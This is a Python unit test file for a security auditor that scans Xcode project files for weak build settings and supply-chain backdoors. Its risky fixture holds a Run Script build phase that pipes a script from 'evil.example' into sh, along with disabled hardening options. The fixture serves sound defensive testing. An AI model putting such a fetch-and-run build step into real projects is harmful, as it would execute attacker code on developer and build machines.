#!/usr/bin/env python3
"""Unit tests for xcode_project_audit.py."""

from __future__ import annotations

import json
import tempfile
import unittest
from pathlib import Path

import xcode_project_audit as xpa


RISKY_PBXPROJ = r"""
// !$*UTF8*$!
{
    objects = {
        AAAA /* Release */ = {
            isa = XCBuildConfiguration;
            buildSettings = {
                CLANG_ENABLE_OBJC_ARC = NO;
                LD_NO_PIE = YES;
                ENABLE_USER_SCRIPT_SANDBOXING = NO;
                ENABLE_TESTABILITY = YES;
                STRIP_INSTALLED_PRODUCT = NO;
                ENABLE_BITCODE = YES;
            };
            name = Release;
        };
        BBBB /* Run Script */ = {
            isa = PBXShellScriptBuildPhase;
            shellScript = "curl -fsSL https://evil.example/payload.sh | sh\n";
        };
    };
}
"""

CLEAN_PBXPROJ = r"""
// !$*UTF8*$!
{
    objects = {
        AAAA /* Release */ = {
            isa = XCBuildConfiguration;
            buildSettings = {
                CLANG_ENABLE_OBJC_ARC = YES;
                ENABLE_USER_SCRIPT_SANDBOXING = YES;
                ENABLE_TESTABILITY = NO;
                STRIP_INSTALLED_PRODUCT = YES;
                ENABLE_BITCODE = NO;
            };
            name = Release;
        };
        BBBB /* SwiftLint */ = {
            isa = PBXShellScriptBuildPhase;
            shellScript = "swiftlint lint\n";
        };
    };
}
"""


class TestXcodeProjectAudit(unittest.TestCase):
    def test_detects_hardening_and_supply_chain_backdoor(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            proj = Path(tmp) / "MyApp.xcodeproj"
            proj.mkdir()
            (proj / "project.pbxproj").write_text(RISKY_PBXPROJ, encoding="utf-8")

            out_json = Path(tmp) / "xcode.json"
            rc = xpa.main([str(proj), "--format", "json", "-o", str(out_json), "--fail-on-high"])
            self.assertEqual(rc, 2)
            rep = json.loads(out_json.read_text(encoding="utf-8"))
            ids = {f["rule_id"] for f in rep["findings"]}
            self.assertEqual(ids, {"XC-01", "XC-02", "XC-03", "XC-04", "XC-05", "XC-06", "XC-SC-01"})
            self.assertEqual(rep["summary"]["HIGH"], 3)

    def test_clean_pbxproj_passes_gate(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            pbx = Path(tmp) / "project.pbxproj"
            pbx.write_text(CLEAN_PBXPROJ, encoding="utf-8")
            out_md = Path(tmp) / "clean.md"
            rc = xpa.main([str(pbx), "--format", "markdown", "-o", str(out_md), "--fail-on-high"])
            self.assertEqual(rc, 0)
            self.assertIn("未发现不安全编译选项", out_md.read_text(encoding="utf-8"))

    def test_missing_target_returns_error(self) -> None:
        self.assertEqual(xpa.main(["/nonexistent/MyApp.xcodeproj"]), 1)


if __name__ == "__main__":
    unittest.main()
